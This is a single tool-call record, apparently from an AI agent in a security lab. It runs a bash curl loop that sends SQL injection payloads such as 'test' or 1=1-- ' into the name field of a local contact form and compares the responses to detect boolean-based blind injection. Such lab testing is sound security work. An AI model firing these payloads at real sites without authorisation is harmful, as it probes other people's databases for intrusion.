# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"t(){ curl -s -o /tmp/r.txt -D /tmp/h.txt -w 'loc=%{redirect_url} ' -X POST http://127.0.0.1:32867/send.php --data-urlencode \"email=a@b.com\" --data-urlencode \"fullname=$1\" --data-urlencode \"phone=123\" --data-urlencode \"subject=t\"; echo \"$1\"; grep -c 'Contact sent successfully' /tmp/r.txt; grep -i 'Location' /tmp/h.txt; }\nt test\nt \"test'\"\nt \"test' and 1=1-- \"\nt \"test' and 1=2-- \"\nt \"test' or 1=1-- \"\nt 'test\"'"},"identifier":"curl_location_compare"}
```

